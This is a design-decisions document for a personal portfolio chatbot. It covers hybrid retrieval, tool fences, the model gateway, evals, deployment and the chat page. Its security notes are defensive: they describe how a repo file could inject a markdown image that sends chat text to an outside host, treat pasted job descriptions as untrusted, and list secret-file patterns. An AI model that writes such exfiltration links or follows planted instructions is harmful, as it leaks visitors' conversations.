# Decisions

What I chose, what I turned down, why, and what it costs. How the parts behave step by step is in [ARCHITECTURE.md](ARCHITECTURE.md).

## Search and index

### Code is read when a question needs it, not embedded

- **Choice:** The index holds prose only: my notes, READMEs and docs, and one card per file and per repo ([what is in it](TOOLS_AND_INDEXING.md#what-is-in-the-index)). The server reads the real code when a question needs it, at the commit that is indexed.
- **Rejected:** Embedding pieces of code (functions were cut in half, and a piece did not say where it came from). A parser for each language (one more dependency each).
- **Why:** A card says what a file is and which names it defines, and that is what "where does he rate-limit requests" has to match. The code that is read is exact.
- **Cost:** The search has to find the right card first. In the eval, the fact was in the code that was read for 9 of 20 questions ([TESTING.md](TESTING.md#retrieval-eval)).

### The text of source files is kept in the index

- **Choice:** The indexer downloads a file anyway to write its card, so it stores the text next to the card in Qdrant. A push replaces both together.
- **Rejected:** Reading from GitHub during the answer, which I did first. A table in Postgres (a second place to clean up on every push). A bigger cache in memory (about 760 downloads after every deploy).
- **Why:** In five stored answers of 26 December 2026, finding the sources took 26 to 29 ms without a download and 772 to 966 ms with one. After the change the median for a new question went from 483 ms to 69 ms ([how I measured it](TESTING.md#speed-of-an-answer)).
- **Cost:** The text of my files is on my server, so a repo that I make private has to [leave the index](TOOLS_AND_INDEXING.md#when-a-repo-becomes-private-or-is-deleted).

### Code reads work without the model calling a tool

- **Choice:** The server replaces the first two file cards of a search with an 80-line window of the real file. The model may ask for one more file (`read_file`), on the web only.
- **Rejected:** Leaving every read to the model.
- **Why:** The local 3B model is weak at tool calls: it skips them, makes up paths or loops. This way an answer about code needs no tool call.
- **Cost:** Some questions that are not about code get two files they do not need.

### Hybrid search with split identifiers, fused in Python

- **Choice:** One search by meaning (dense, bge-small) and one by words (BM25), merged with reciprocal rank fusion in `retriever.py`. For BM25, names such as `SlidingWindowAlgorithm` are also written out as words.
- **Rejected:** The dense search alone (it misses short exact words such as CGPA, CodeChef or AtCoder). The fusion inside Qdrant (it ordered equal scores differently from run to run, so [the eval was not stable](incidents.md#same-index-different-eval-numbers)).
- **Why:** Meaning finds other wordings, and BM25 finds names. Equal scores are ordered by the point id and the dense search is exact, so a question gets the same ranking every time.
- **Cost:** An exact search compares the question with every item. That is fine for an index of my size (1,717 items after the first full fill), but a much larger one would need an approximate search.

### Context size: top 6

- **Choice:** The search returns 6 chunks (`RETRIEVAL_TOP_K`).
- **Rejected:** 4 chunks (on the tune questions the right file was among them for 0.62 instead of 0.71, 14 December 2026). A separate search for my notes or for file cards (I measured both, and neither beat one search with 6). The runs are in [experiments.md](../backend/eval/experiments.md).
- **Why:** A wrong answer costs a recruiter more than a short wait.
- **Cost:** About 1.8 s until the first word on the local 3B model: 4.72 s with 6 chunks and 2.92 s with 4 ([TESTING.md](TESTING.md#speed-of-an-answer)).

### A message with several questions is searched one question at a time

- **Choice:** A message with three to six questions is searched once per question. The best results of each are taken in turn, up to 8 chunks.
- **Rejected:** One search over the whole message. In a message with six questions it did not find the education part of my resume, and the answer said that my CGPA is not known.
- **Cost:** Up to six searches for one message. With more questions than that it is one search again, because 2,000 characters can hold over a hundred question marks.

### Follow-up questions are rewritten before search

- **Choice:** A very short message, or one with a word such as "it" or "that", gets the last two questions and the last repo named in front of it, for the search only.
- **Rejected:** Asking a model to rewrite it (one more model call for every follow-up).
- **Why:** The search sees only the text it gets, and "does it use Redis?" does not say what "it" is.
- **Cost:** The rules are short lists of English words, so a follow-up in other words is searched as it stands.

### Other people inside my repos are labelled, not trusted

- **Problem:** Persona-Ai has prompt files in the voice of real mentors, and WebCloner has pages copied from other sites. A question about how I practise once got an answer that [credited someone else](incidents.md#an-answer-credited-someone-else).
- **Choice:** Every item is marked `own` or `third_party`. Third-party items come back only when the question names their repo, and then the model is told that other people wrote them.
- **Rejected:** Only a rule in the prompt (the 3B model did not follow it). Leaving the files out (then questions about these apps cannot be answered).
- **Cost:** I have to list such files by hand in `repos.yaml`.

### Secrets are not indexed

- **Choice:** A file is skipped when its name looks like a secret (`.env`, `*.pem`, `credentials*.json`), or its text does: a private key, a known kind of token, a connection string with a password. The same check runs when a file is read for an answer. The patterns are in `src/indexing/filters.py`.
- **Why:** Everything in the index can be quoted in an answer.
- **Cost:** A file that only looks as if it had a key is left out too. Each one is logged and counted.

### Only part of the Diablo repo is indexed

- **Choice:** Of this repo, the index has my notes in `backend/data/`, the README and `docs/ARCHITECTURE.md`.
- **Why:** The two pages let Diablo explain itself. The prompts and the eval questions have to stay out, or the eval would find its own answers.
- **Cost:** It cannot answer from the other docs, this one included.

### Facts about me come from the index, not the prompt

- **Choice:** The prompt only says how to behave. Facts about me are in `backend/data/` or in a repo, and ratings and recent work come from the live tools. One line of the prompt names my three main projects, so that "who is he?" starts with them. A test fails when any other fact about me gets into a prompt.
- **Why:** A fact in the prompt has no source, and nobody notices when it is out of date.
- **Cost:** What the search does not find, Diablo does not know.

When my files disagree, `resume.md` wins, and the prompt says so.

### Index with the GitHub API, not git clone

- **Choice:** A full index asks GitHub for the list of files at a commit and downloads each one. After a push it asks which files changed.
- **Rejected:** `git clone` for each index.
- **Why:** No git in the image, one client for both cases, and only the files I index are downloaded.
- **Cost:** Many small requests, which [timed out once](incidents.md#indexing-timed-out-on-a-repo-with-many-files). Without a token GitHub allows 60 API calls an hour.

### Push to index: Postgres queue, one worker in the app

- **Choice:** The webhook checks the signature and stores a job in a Postgres table. A loop inside the API process claims the jobs with `FOR UPDATE SKIP LOCKED`, one at a time, and tries a failing one up to 5 times with growing waits ([step by step](TOOLS_AND_INDEXING.md#a-push-step-by-step)).
- **Rejected:** Redis or another queue service (one more thing to run). Indexing inside the webhook request (GitHub would have to wait for it). A container of its own for the worker (too much for about two pushes a day).
- **Why:** Postgres is there anyway, and jobs in a table survive a restart.
- **Cost:** Indexing shares CPU and memory with the chat. `WORKER_ENABLED=false` turns the loop off, if I ever move it out.

### Point ids from repo, path and position

- **Choice:** The id of an item is made from its repo, path and position (uuid5). When a file changes, the leftover old pieces are deleted first, then the new ones are written, and the first piece of the file last.
- **Rejected:** Random ids. Only writing over the old ones (when a file gets shorter, old pieces stay behind).
- **Why:** After a crash halfway the first piece still has the old version, so the next run sees a changed file and does it again.
- **Cost:** For a moment a search can find old and new pieces of one file together.

### Own splitter instead of langchain-text-splitters

- **Choice:** `chunker.py` splits prose at headings, then at paragraphs, lines and words, into 1,000 characters with 200 overlap. Each chunk starts with the headings it sits under.
- **Rejected:** `langchain-text-splitters` (about a dozen packages for one function).
- **Why the headings:** A chunk about batching in my notes never said that it was about Sasta Ollama, and an answer called it "a project unnamed in the context".
- **Cost:** About 100 lines that I have to test myself.

## Answers

### Plain streamed prose, with one tool line

- **Choice:** The model answers in plain text, which the visitor sees as it is written. A tool call is one line, `TOOL: {json}`. The server holds back any text that could still become such a line.
- **Rejected:** The whole answer as JSON, with a second call to repair it. The small model often broke the JSON, and the repair [replaced answers that the visitor had already read](incidents.md#answers-replaced-by-formatting-issue).
- **Why:** Plain text cannot fail to parse. Only the tool line has a fixed shape.
- **Cost:** The code that finds and holds back the tool line is my own (`reply_stream.py`).

### Six tools, each with a fence

- **Choice:** The model can ask for six tools, and the server decides what each call may do. A line with an unknown tool, a wrong field or a tool the channel does not offer never runs.
  - `read_file` reads up to 120 lines of any file in the index, at the indexed commit, because the search may have missed the right one. A made-up path is refused.
  - `get_cp_profiles`, `list_my_repos` and `get_repo_activity` read live data. My account names come from the settings, never from the visitor.
  - `check_availability` is the only source of the times a visitor can pick.
  - `book_meeting` makes one booking, after a yes to a question that the server itself asked ([the conditions](API.md#booking)).
- **Rejected:** `list_files` (the repo card has the folders). `search_knowledge_base` (the search always runs before the model, so this only let it loop).
- **Why:** The model can be wrong, or a text in a repo can steer it. The checks in the code hold in both cases.
- **Cost:** One round of tools per question, so a question that needs two lookups after each other gets one.

### The system prompt does not change between questions

- **Choice:** The date, the sources and the question go into the last user message. The system prompt is the same for every question on a channel.
- **Why:** The model server can keep the start of the prompt in its cache and does not have to read it again.
- **Cost:** The sources come after the cached part, so they are read again even when a question is repeated.

### Model calls: gateway first, direct fallback

- **Choice:** Every model call goes to my gateway. `main` writes the answers. `small` reads a pasted job description, and a spoken email address that my rules cannot repair. If the gateway fails before the first text and `HF_TOKEN` is set, the call goes to the Hugging Face router instead. On my server `HF_TOKEN` is not set, so there the gateway has to be up.
- **Rejected:** A fallback after a 429 (that is the gateway doing its job). A fallback after the first text (a change of model in the middle of a sentence is worse than an error).
- **Why:** The gateway has the keys, the limits and the budget, so Diablo needs none of them.
- **Cost:** One more service that can be down.

The names at the ends are the error codes the page gets. The gateway has 3 s to take the connection and 30 s to send the first text.

```mermaid
flowchart TD
  A["Call the gateway"] --> B{"What comes back?"}
  B -->|"first text<br/>in time"| OK["Stream the answer,<br/>no switch after this"]
  B -->|"429"| R["rate_limited"]
  B -->|"another 4xx"| U["model_unavailable"]
  B -->|"refused, 5xx,<br/>no text or too slow"| H{"HF_TOKEN set?"}
  H -->|"no, it was<br/>too slow"| Y["model_busy"]
  H -->|"no, the rest"| U
  H -->|"yes"| F{"Under the cap<br/>per minute?"}
  F -->|"no"| U
  F -->|"yes"| D["Hugging Face router<br/>answers"]
```

Busy and down are two codes, because a busy model is worth another try in a few seconds.

### Web answers are capped at 2000 tokens, and a cut-off answer stays

- **Choice:** `max_tokens` is 2,000 on the web and 400 on the phone. When an answer hits the cap, the text stays and is marked as cut off.
- **Rejected:** Asking again or repairing it (it usually hits the same limit and doubles the wait).
- **Why:** The hosted model thinks before it writes, and the thinking counts. With 600, [answers were cut off or empty](incidents.md#hosted-model-ran-out-of-tokens-and-the-direct-fallback-had-never-worked). The prompt still asks for short answers.
- **Cost:** The gateway sets the whole 2,000 aside from my limit until an answer is finished.

### Rate limiting lives in the gateway, not in Diablo

- **Choice:** The gateway limits my key and each visitor, and answers 429 with a reason and a time. Diablo passes that on, and the page counts down.
- **Rejected:** A limiter in the app (forgotten at every restart), or one in Postgres or Redis (a second limiter for the same job).
- **Why:** Diablo's part is to send a visitor id that nobody can choose: a salted hash of the address that Caddy saw, or Vapi's call id on the phone.
- **Cost:** The gateway does not see everything. The direct fallback has a cap of its own, 20 calls a minute for all visitors. Requests that reach no model have no limit, so the body size is capped and the status page and the calendar are cached.

### Private matters are refused before the model

- **Problem:** "what's his expected salary?" was answered "3000.00". The search had found the `salary` field of an `Employee` class in a school project, and the small model read it as my pay.
- **Choice:** A list of patterns catches questions about pay, age, religion and caste, politics, health, relationships, gender and nationality, my exact address and my family's contact details. They get a fixed sentence without a model call. The prompt has the same rule, for a question that no pattern catches.
- **Rejected:** Exceptions for technical questions with a private word in them, such as "the health of a provider". Every version also let some private questions through.
- **Why:** A wrong answer about these does harm, so it is not left to the model alone.
- **Cost:** Some technical questions are refused ([examples](TESTING.md#known-limit)).

### Two kinds of "no"

- **Choice:** A private matter gets "That's not something I discuss about him." A question my files do not answer gets "I don't have that detail." and a hint to ask me directly. When they answer part of it, the answer gives that part and says what is missing.
- **Rejected:** One sentence for both, which is what Diablo had. A recruiter could not tell "he keeps that private" from "nobody wrote it down".
- **Cost:** The server recognises a "no" by comparing the whole reply with the sentences it knows, so one in new words counts as an answer. Looking for single phrases was worse: it took a good answer with one missing detail for a "no" and hid its sources.

### No images in rendered answers

- **Choice:** An image in an answer becomes its alt text, and links open only for http, https and mailto. The page also sends a `Content-Security-Policy` that allows images only from its own address.
- **Rejected:** Showing the markdown as the model wrote it.
- **Why:** Answers are made from text in repos. A file could make the model write `![x](https://host/?q=<chat text>)`, and the browser would send the chat to that address without a click.
- **Cost:** A picture from a README cannot be shown in an answer.

## Job match, booking and voice

### Job match: a claim without a source is dropped

- **Choice:** Two model calls with a search between them. The first lists what the job description asks for. The second gives a verdict for each point and the numbers of the passages it used. The server keeps "backed" or "partly" only when a number belongs to a passage that was found for that point ([the steps](ARCHITECTURE.md#a-job-description-step-by-step)).
- **Rejected:**
  - One call with my resume in the prompt. It could claim anything, and there would be nothing to check it against.
  - Links written by the model, because it can make up a path. The server makes them from the passages.
  - A score in percent. I could not say what 73% means, but I can show 6 of 8 points and their files.
  - One model call per point, which is eight calls for one visitor.
- **Why a passage needs a word of the point in it:** The search always finds something, for Kafka too, and a model that gets a text about something close is tempted to call it "partly".
- **The pasted text is not trusted.** An order in it can become a point at most, and a point without a passage is never backed. The second call does not see the text at all.
- **Cost:** The server can check that a passage belongs to the point, but not that the model read it correctly, so every point shows its files. A match with the largest text counts as about 9,800 of my 20,000 tokens a minute at the gateway, so two fit into the same minute.

### Booking: IST only, look up and book, nothing else

- **Choice:** Chat and voice can look up free times and book one, always in IST. On the web the server answers "I'd like to book a call" and "is 4 pm free tomorrow?" by itself, without the model.
- **Rejected:** Cancelling and moving a meeting in the chat (the email from Cal.com has links for both). Other time zones (one zone leaves less to get wrong).
- **Why without the model:** Of two answers that took 7.4 s and 8.9 s on 26 December 2026, the calendar needed at most 0.6 s. The model spent the rest listing times that the form shows anyway. Once it also answered "Is 4 pm free tomorrow?" by copying its last reply, without looking.
- **Cost:** The patterns take only plain messages. Everything else still goes to the model.

### Voice: Vapi custom LLM, secret required

- **Choice:** `POST /chat/completions` speaks OpenAI's format for Vapi's custom LLM. It needs a shared secret, and without one configured every request is refused. Problems are spoken with status 200, because an error code would end the call.
- **Why a header of its own:** Vapi's docs (read on 14 December 2026) say that `model.headers` may not carry `Authorization`, so my setup script sends the secret as `X-Vapi-Secret`. It also turns recording off, which is on by default there.
- **Cost:** A caller gets no sources. The line is experimental.

## Evals

### Eval: a pinned corpus, a tune and holdout split, intervals

- **Choice:** The eval has an index of its own with my repos at fixed commits. I tune on one part of the questions and check on the other, and every hit rate has a Wilson 95% interval. CI fails when the holdout drops under [fixed minimums](TESTING.md#the-gate).
- **Rejected:** Running it against the live index (that changes with every push, so the numbers would too). Tuning on all questions.
- **Cost:** The pinned repos get old. Eight repos that the live index has are not in it (llm-gateway, sasta-ollama, kyrosaga, Typeahead-System, Khaao, razor_pay-hackathon, CSES-BOOKMARKER and wisecow), because old and new numbers can be compared only while it stays the same.

### Groundedness is lexical

- **Choice:** `eval.answers` counts a sentence as supported when most of its words are in one of the passages that were found. In CI it runs the whole answer path against the mock model.
- **Rejected:** A model as the judge in CI (no test may call a paid model). It is an option that I can start by hand.
- **Cost:** It cannot see a wrong statement that is made of the right words. In CI it only shows that the parts work together.

## Server

### One VM with Compose, not a Hugging Face Space

- **Choice:** Diablo and the gateway run on one free Oracle Cloud ARM server, as two Docker Compose projects behind one Caddy ([the picture](ARCHITECTURE.md#where-it-runs)).
- **Moved from:** A Hugging Face Space with a hosted Qdrant and a hosted Postgres.
- **Why:** One machine and one domain for both, two accounts less, and a disk that stays, which a Space does not have.
- **Cost:** When this machine is down, both sites are down.

### Deployment

How a commit gets to the server is in [DEPLOYMENT.md](DEPLOYMENT.md). These are the choices behind it.

- **Build once in CI, pull by digest on the server.** CI builds the image, scans exactly that one and pushes it to ghcr.io. `deploy.sh` refuses an image that was not built from the commit it is asked to deploy.
  - *Rejected:* Building on the server, which I did first. It took about 5 minutes of CPU while the site was serving, and what ran was not what had been scanned.
  - *Note:* The images are public, so the server needs no login for them. They hold no secret.
- **A deploy key that can run one command.** GitHub Actions connects over ssh with a key that can only run `vm-deploy diablo`. If the key leaks, it can deploy only an image from my registry whose commit is on `main`.
  - *Rejected:* A program on the server that pulls new versions (one more thing to run, and its result would not show in the workflow). Kubernetes (far too much for one machine with two small apps). My own ssh key in GitHub (it can do anything).
- **Replace in place, behind a health check.** The new container has to be healthy and report the new version, or the old one comes back.
  - *Rejected:* Two copies side by side. On one machine they would share the ports and the database and use the memory I keep free.
  - *Cost:* Nothing answers for a few seconds. Caddy holds the requests until then ([what a visitor notices](DEPLOYMENT.md#what-a-visitor-notices)).
- **Caddy's settings for this are written twice.** Diablo's site block has its own copy of four lines from the gateway's `Caddyfile`. If it borrowed them, Caddy could not start after a rollback of the gateway to a version without them, and both sites would be down. The reasons for the settings are in the [gateway's DECISIONS.md](https://github.com/Raghavendra1729-cell/llm-gateway/blob/main/docs/DECISIONS.md#deployment).
- **One lock for both apps, and never backwards.** They share one Caddy and one Docker, so only one deploys at a time. A commit older than the running one is refused, so an old workflow that is run again cannot replace a newer version.
- **Only a push to `main` of this repo deploys.** The deploy is the last job of `ci.yml`.
  - *Rejected:* A `workflow_run` trigger. It also matches a pull request from a fork whose branch is called `main`, and would deploy that code to my server.
- **Postgres is dumped, Qdrant is rebuilt.** Everything in Qdrant comes from GitHub and can be read again. Postgres is dumped every night and before a deploy that changes its tables.

### A public host

- **Other websites cannot call the API from a browser** unless `ALLOWED_ORIGINS` lists them. Before, any page could make its visitors spend my model budget.
- **`/metrics` needs a key,** and without one configured it is off. Prometheus has a token that opens nothing else.
- **Errors of index jobs are only on the admin route,** because they can hold hostnames and addresses.
- **Voice checks the secret before it reads the body,** so a stranger cannot make the server parse anything.
- **A download from GitHub stops at the size cap while it runs,** because the length in the header can be missing or wrong.

### Traces hold no visitor text

- **Choice:** Each answer leaves a trace in Postgres for 30 days: the times, the files that were found, the tool calls and who answered. The question, the answer, email addresses and IP addresses are not in it. A log line has only the length of a message and a short hash.
- **Why:** That is enough to see why an answer was slow or used the wrong files, and nothing personal is kept.
- **Cost:** I cannot read which questions went wrong. I have to ask them myself.

## The page

### Chat UI: the answer and its sources

- **Choice:** The answer is plain serif text without a bubble, and under it is the list of files it came from. The rest is quiet: one blue, thin borders, little motion ([the look](../chat-ui/README.md#look)).
- **Rejected:** The first theme with yellow, orange and black shadows. Everything on it was loud, so the answer did not stand out. Avatars, bouncing dots and a theme switch went too.
- **Why:** A recruiter reads the answer, and an engineer checks the files. The font and the blue are the ones of my gateway page and the Sasta playground, so the three look related.

### Small choices

- **The page is in TypeScript** and reads the answer with `fetch`, because the browser's `EventSource` can only send a GET.
- **No call button on the page.** It would need Vapi's SDK, a public key and the microphone, so the page shows the phone number instead.
- **Numbered SQL files and no Alembic.** There are four tables, and Alembic would be more code than the schema.
- **At most 8 files are indexed at a time,** from the lookup to the write. With only the downloads limited, [Qdrant timed out](incidents.md#qdrant-timed-out-writing-a-large-repo).

### Cut on purpose

- Saved conversations, and thumbs up and down: nobody logs in, and stored visitor text would be a risk with no use.
- A chat endpoint without streaming: the page only uses the stream, and voice has its own route.
- A table for eval runs: the status page reads the result file in the repo.
